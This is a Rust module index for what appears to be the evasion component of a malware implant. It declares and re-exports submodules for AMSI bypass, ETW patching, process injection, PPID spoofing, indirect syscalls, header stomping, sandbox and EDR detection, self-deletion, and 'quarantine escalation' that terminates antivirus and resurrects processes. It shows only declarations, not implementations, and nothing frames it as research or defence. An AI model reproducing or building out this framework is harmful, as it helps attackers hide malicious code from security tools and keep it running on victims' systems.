//! Stealth and Evasion Module
//!
//! Cross-platform evasion framework. Windows-only modules and re-exports
//! are explicitly guarded with #[cfg(target_os = "windows")].

//
// CORE EVASION — cross-platform
//
pub mod av_evasion;
pub mod signature_evasion;
pub mod behavioral_camouflage;
pub mod evasion_controller;
pub mod sandbox_check;
pub mod anti_vm;
pub mod edr_checker;
pub mod sleep_obfuscator;
pub mod self_deletion;

//
// WINDOWS-ONLY MODULES
//
#[cfg(target_os = "windows")]
pub mod amsi_bypass;

#[cfg(target_os = "windows")]
pub mod etw_patcher;

#[cfg(target_os = "windows")]
pub mod indirect_syscall;

#[cfg(target_os = "windows")]
pub mod ppid_spoofer;

#[cfg(target_os = "windows")]
pub mod process_injector;

#[cfg(target_os = "windows")]
pub mod pool_party;

#[cfg(target_os = "windows")]
pub mod header_stomper;

// Threat response (Windows-only — NtAPI, registry, Edge masquerade)
#[cfg(target_os = "windows")]
pub mod isolation_detector;
#[cfg(target_os = "windows")]
pub mod pid_hunter;
#[cfg(target_os = "windows")]
pub mod process_migrator;
#[cfg(target_os = "windows")]
pub mod watchdog;

// Quarantine Escalation — mutual process resurrection + AV termination
pub mod quarantine_escalation;

//
// ARCHITECTURE-SPECIFIC
//
#[cfg(target_arch = "aarch64")]
pub mod syscall_aarch64;

#[cfg(target_os = "macos")]
pub mod header_stomper_macho;

//
// RE-EXPORTS
//

// ETW Patching — Windows only
#[cfg(target_os = "windows")]
pub use etw_patcher::{patch_etw, is_etw_patched, EtwPatchStatus};

// Sleep Obfuscation
pub use sleep_obfuscator::{ekko_sleep, SleepObfuscator};

// Self Deletion
pub use self_deletion::{delete_self, DeletionMethod, DeletionResult};

// Process Injection — Windows only
#[cfg(target_os = "windows")]
pub use process_injector::{ProcessInjector, InjectionMethod, InjectionResult};

#[cfg(target_os = "windows")]
pub use pool_party::{PoolPartyInjector, PoolPartyVariant, PoolPartyResult};

#[cfg(target_os = "windows")]
pub use header_stomper::{stomp_self, stomp_module, is_stomped, StompResult};

// Indirect Syscalls — Windows only
#[cfg(target_os = "windows")]
pub use indirect_syscall::{IndirectSyscallManager, SyscallInfo};

// PPID Spoofing — Windows only
#[cfg(target_os = "windows")]
pub use ppid_spoofer::{PpidSpoofer, SpoofResult, spawn_under_explorer, spawn_stealth};

// Sandbox Detection
pub use sandbox_check::SandboxResult;

// AArch64 syscall gate
#[cfg(target_arch = "aarch64")]
pub use syscall_aarch64::{init as init_aarch64_syscalls, syscall_by_name, Aarch64SyscallManager};

// macOS Mach-O stomper
#[cfg(target_os = "macos")]
pub use header_stomper_macho::{
    stomp_self as stomp_self_macho,
    stomp_module as stomp_module_macho,
    is_stomped as is_stomped_macho,
};
